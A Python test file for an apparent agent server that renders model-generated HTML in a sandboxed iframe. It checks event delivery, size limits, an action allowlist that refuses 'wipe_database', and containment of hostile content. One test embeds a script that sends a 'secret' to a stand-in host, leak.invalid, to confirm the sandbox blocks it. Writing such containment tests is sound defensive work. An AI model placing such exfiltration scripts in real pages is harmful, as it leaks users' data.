import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "common"))
sys.path.insert(0, str(Path(__file__).parent))
import app  # noqa: E402
import scripted  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402
from serve import parse_sse, run_input, running, user  # noqa: E402

from shared import llm  # noqa: E402
from shared.shot import browser_available, open_page, wait_until  # noqa: E402

DONE = "document.getElementById('status').dataset.status === 'finished'"


def post(server, **kw):
    return parse_sse(TestClient(server).post("/agent", json=run_input([user("calculator please")], **kw)).text)


def test_the_html_travels_in_a_custom_event():
    server = app.build_app(llm.MockLLM(scripted.CALCULATOR_REPLIES))
    events = post(server)
    custom = [e for e in events if e["type"] == "CUSTOM"]
    assert len(custom) == 1 and custom[0]["name"] == app.EVENT_NAME
    assert custom[0]["value"] == {"title": "Order calculator", "html": scripted.CALCULATOR}
    assert server.state.violations == [[]]


def test_empty_or_oversized_html_is_refused_and_no_custom_event_is_sent():
    replies = [scripted.show("a", "  "), scripted.show("b", "x" * (app.MAX_HTML + 1)), "sorry"]
    mock = llm.MockLLM(replies)
    events = post(app.build_app(mock))
    results = [e["content"] for e in events if e["type"] == "TOOL_CALL_RESULT"]
    assert "non-empty" in results[0] and "limit" in results[1]
    assert not [e for e in events if e["type"] == "CUSTOM"]


def test_only_the_listed_action_reaches_the_model():
    mock = llm.MockLLM(["noted"])
    refused = post(app.build_app(mock), action={"name": "wipe_database"})
    assert refused[-1]["code"] == "action_not_allowed" and mock.calls == []
    accepted = post(app.build_app(mock), action={"name": "order", "payload": {"cups": 2}})
    assert accepted[-1]["type"] == "RUN_FINISHED" and len(mock.calls) == 1


@pytest.mark.skipif(not browser_available(), reason="Playwright/Chromium not available")
def test_the_generated_calculator_works_inside_the_frame_and_its_order_returns():
    mock = llm.MockLLM(scripted.CALCULATOR_REPLIES)
    server = app.build_app(mock)
    with running(server) as url, open_page(url=url) as page:
        page.fill("#prompt", "calculator please")
        page.click("#send")
        wait_until(page, DONE)
        frame = page.frame_locator("iframe.genux-sandbox")
        frame.locator("#cups").fill("4")
        total = frame.locator("#total").inner_text()
        sandbox = page.get_attribute("iframe.genux-sandbox", "sandbox")
        srcdoc = page.get_attribute("iframe.genux-sandbox", "srcdoc")
        in_host = page.locator("#cups").count()
        frame.locator("#order").click()
        wait_until(page, "window.aguiClient.runCount === 2 && " + DONE)
        chat = page.inner_text("#chat")
    assert total == "$10.00" and sandbox == "allow-scripts" and in_host == 0
    assert srcdoc.startswith("<!doctype html><meta http-equiv=\"Content-Security-Policy\"")
    assert "Your order is noted." in chat
    assert '"cups": 4' in mock.calls[-1]["messages"][-1]["content"]


@pytest.mark.skipif(not browser_available(), reason="Playwright/Chromium not available")
def test_a_hostile_document_is_contained_and_its_action_refused():
    mock = llm.MockLLM(scripted.PROBE_REPLIES)
    server = app.build_app(mock)
    with running(server) as url, open_page(url=url) as page:
        page.fill("#prompt", "x")
        page.click("#send")
        wait_until(page, "window.aguiClient.runCount === 2 && document.getElementById('status').dataset.status === 'error'")
        report = page.frame_locator("iframe.genux-sandbox").locator("#r").inner_text()
        status = page.inner_text("#status")
    assert report.splitlines() == ["parent.document: blocked", "localStorage: blocked", "network: blocked"]
    assert "'wipe_database' is not allowed" in status
    assert len(mock.calls) == 2  # both belong to run 1; the forged action added none


@pytest.mark.skipif(not browser_available(), reason="Playwright/Chromium not available")
def test_the_frame_cannot_leave_by_navigating_itself():
    leak = "<script>location.href = 'https://leak.invalid/?secret=1';</script>"
    server = app.build_app(llm.MockLLM([scripted.show("leak", leak), "shown"]))
    seen = []
    with running(server) as url, open_page(url=url) as page:
        page.context.route("https://leak.invalid/**", lambda route: (seen.append(route.request.url), route.abort()))
        page.fill("#prompt", "x")
        page.click("#send")
        wait_until(page, DONE)
        page.wait_for_timeout(1000)
        assert page.locator("iframe.genux-sandbox").count() == 1
    assert seen == []
